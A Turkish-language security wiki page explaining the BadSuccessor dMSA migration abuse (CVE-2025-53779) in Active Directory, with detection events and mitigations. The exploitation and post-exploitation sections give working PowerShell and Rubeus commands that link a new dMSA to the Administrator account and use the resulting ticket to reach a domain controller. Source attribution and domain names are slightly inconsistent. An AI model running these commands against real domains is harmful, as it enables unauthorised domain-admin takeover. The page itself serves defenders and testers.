# <span class="translation-source-anchor" id="badsuccessor-privilege-escalation-via-delegated-msa-migration-abuse"></span>BadSuccessor: Yetkilendirilmiş MSA Geçişinin Kötüye Kullanılmasıyla Ayrıcalık Yükseltme

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Genel bakış

Yetkilendirilmiş Yönetilen Hizmet Hesapları (**dMSA**), Windows Server 2025 ile sunulan **gMSA**’nın yeni nesil halefidir.  Meşru bir geçiş iş akışı, yöneticilerin izinleri şeffaf biçimde koruyarak *eski* bir hesabı (kullanıcı, bilgisayar veya hizmet hesabı) dMSA ile değiştirmesine olanak tanır.  İş akışı, `Start-ADServiceAccountMigration` ve `Complete-ADServiceAccountMigration` gibi PowerShell cmdlet’leri aracılığıyla sunulur ve **dMSA nesnesinin** iki LDAP özniteliğine dayanır:

* **`msDS-ManagedAccountPrecededByLink`** – Yerine geçilen (eski) hesaba yönelik *DN bağlantısı* .
* **`msDS-DelegatedMSAState`**       – Geçiş durumu (`0` = yok, `1` = sürüyor, `2` = *tamamlandı*).<sup>[[1]](#references)</sup>

Bir saldırgan bir OU içinde **herhangi bir** dMSA oluşturabilir ve bu iki özniteliği doğrudan değiştirebilirse, LSASS ve KDC dMSA’yı bağlantı verilen hesabın *halefi* olarak kabul eder.  Saldırgan daha sonra dMSA olarak kimlik doğruladığında, **bağlantı verilen hesabın tüm ayrıcalıklarını devralır** – Administrator hesabı bağlantı verilmişse **Etki Alanı Yöneticisi** ayrıcalıklarına kadar.<sup>[[1]](#references)</sup>

Bu tekniğe 2025 yılında Unit 42 tarafından **BadSuccessor** adı verildi. Microsoft daha sonra bu tekniğe **CVE-2025-53779** numarasını atadı ve **Ağustos 2025**’te bir güvenlik güncelleştirmesi yayımladı. Teknik, yamalanmamış Windows Server 2025 ortamlarında ve tehlikeli OU yetkilendirmelerinin incelenmesinde hâlâ önemini koruyor.<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>

Yama uygulanmış DC’lerde de saldırgan geçiş özniteliklerini yazabiliyorsa, [iki taraflı bir dMSA geçişi](acl-persistence-abuse/BadSuccessor.md#bettersuccessor-after-the-kdc-patch) hedef hesabı açığa çıkarabilir. Bu, ilk baştaki rastgele hedeflere yönelik saldırıdan daha dar kapsamlıdır.

### <span class="translation-source-anchor" id="attack-prerequisites"></span>Saldırı için ön koşullar

1. Bir **Organizasyon Birimi (OU)** içinde nesne oluşturmaya *izin verilen* *ve* aşağıdakilerden en az birine sahip olan bir hesap:
   * `Create Child` → **`msDS-DelegatedManagedServiceAccount`** nesne sınıfı
   * `Create Child` → **`All Objects`** (genel oluşturma)
2. LDAP ve Kerberos’a ağ bağlantısı (standart etki alanına katılmış senaryo / uzaktan saldırı).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="enumerating-vulnerable-ous"></span>Güvenlik Açığı Bulunan OU’ları Sayımlama

Unit 42, her OU’nun güvenlik tanımlayıcılarını ayrıştıran ve gerekli ACE’leri vurgulayan bir PowerShell yardımcı betiği yayımladı:<sup>[[1]](#references)</sup>

```powershell
Get-BadSuccessorOUPermissions.ps1 -Domain contoso.local
```

Betik, arka planda `(objectClass=organizationalUnit)` için sayfalandırılmış bir LDAP araması yapar ve her `nTSecurityDescriptor` içinde şunları denetler:

* `ADS_RIGHT_DS_CREATE_CHILD` (0x0001)
* `Active Directory Schema ID: 31ed51fa-77b1-4175-884a-5c6f3f6f34e8` (nesne sınıfı *msDS-DelegatedManagedServiceAccount*)

## <span class="translation-source-anchor" id="exploitation-steps"></span>İstismar adımları

Yazılabilir bir OU belirlendikten sonra saldırganın yalnızca 3 LDAP yazma işlemi yapması yeterlidir:<sup>[[1]](#references)</sup>

```powershell
# 1. Create a new delegated MSA inside the delegated OU
New-ADServiceAccount -Name attacker_dMSA \
                     -DNSHostName host.contoso.local \
                     -Path "OU=DelegatedOU,DC=contoso,DC=com"

# 2. Point the dMSA to the target account (e.g. Domain Admin)
Set-ADServiceAccount attacker_dMSA -Add \
    @{msDS-ManagedAccountPrecededByLink="CN=Administrator,CN=Users,DC=contoso,DC=com"}

# 3. Mark the migration as *completed*
Set-ADServiceAccount attacker_dMSA -Replace @{msDS-DelegatedMSAState=2}
```

Çoğaltma işleminden sonra saldırgan doğrudan **`attacker_dMSA$` olarak oturum açabilir** veya Kerberos TGT isteyebilir; Windows, *yerine geçen* hesabın belirtecini oluşturur.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="automation"></span>Otomasyon

Birden fazla herkese açık PoC, parola alma ve bilet yönetimi dâhil tüm iş akışını kapsar:

* SharpSuccessor (C#) – [https://github.com/logangoins/SharpSuccessor](https://github.com/logangoins/SharpSuccessor)<sup>[[3]](#references)</sup>
* BadSuccessor.ps1 (PowerShell) – [https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)<sup>[[4]](#references)</sup>
* NetExec modülü – `badsuccessor` (Python) – [https://github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>İstismar Sonrası

```powershell
# Request a TGT for the dMSA and inject it (Rubeus)
Rubeus asktgt /user:attacker_dMSA$ /password:<ClearTextPwd> /domain:contoso.local
Rubeus ptt /ticket:<Base64TGT>

# Access Domain Admin resources
dir \\DC01\C$
```

## <span class="translation-source-anchor" id="detection--hunting"></span>Tespit ve Avcılık

Aşağıdaki Windows Güvenlik Olaylarını izlemek için OU'larda **Nesne Denetimi** 'ni etkinleştirin:<sup>[[1]](#references)[[2]](#references)</sup>

* **5137** – **dMSA** nesnesinin oluşturulması
* **5136** – **`msDS-ManagedAccountPrecededByLink`** özniteliğinin değiştirilmesi
* **4662** – Belirli öznitelik değişiklikleri
  * GUID `2f5c138a-bd38-4016-88b4-0ec87cbb4919` → `msDS-DelegatedMSAState`
  * GUID `a0945b2b-57a2-43bd-b327-4d112a4e8bd1` → `msDS-ManagedAccountPrecededByLink`
* **2946** – dMSA için TGT verilmesi

`4662` (öznitelik değişikliği), `4741` (bilgisayar/hizmet hesabı oluşturulması) ve `4624` (sonraki oturum açma) olaylarının ilişkilendirilmesi, BadSuccessor etkinliğini hızla ortaya çıkarır. **XSIAM** gibi XDR çözümleri kullanıma hazır sorgularla gelir (bkz. kaynaklar).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="mitigation"></span>Azaltma

* **CVE-2025-53779** için Microsoft güvenlik güncelleştirmesini uygulayın ve tüm Windows Server 2025 etki alanı denetleyicilerinin yama düzeyini doğrulayın.<sup>[[6]](#references)</sup>
* **En az ayrıcalık** ilkesini uygulayın; *Hizmet Hesabı* yönetimini yalnızca güvenilir rollere devredin.
* Açıkça gerekmeyen OU'lardan `Create Child` / `msDS-DelegatedManagedServiceAccount` izinlerini kaldırın.
* Yukarıda listelenen olay kimliklerini izleyin ve dMSA oluşturan veya düzenleyen *Tier 0 dışındaki* kimlikler için uyarı verin.

## <span class="translation-source-anchor" id="see-also"></span>Ayrıca bkz.


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [BadSuccessor: Active Directory'de Ayrıcalıkları Yükseltmek için dMSA'yı Kötüye Kullanma – Akamai](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [2] [Unit42 – İyi Hesaplar Nasıl Kötüye Gider: Yetkilendirilmiş Yönetilen Hizmet Hesaplarının İstismarı](https://unit42.paloaltonetworks.com/badsuccessor-attack-vector/)
- [3] [SharpSuccessor PoC](https://github.com/logangoins/SharpSuccessor)
- [4] [BadSuccessor.ps1 – Sızma Testi Araçları Koleksiyonu](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)
- [5] [NetExec BadSuccessor modülü](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/badsuccessor.py)
- [6] [Microsoft Güvenlik Yanıt Merkezi – CVE-2025-53779](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-53779)

{{#include ../../banners/hacktricks-training.md}}
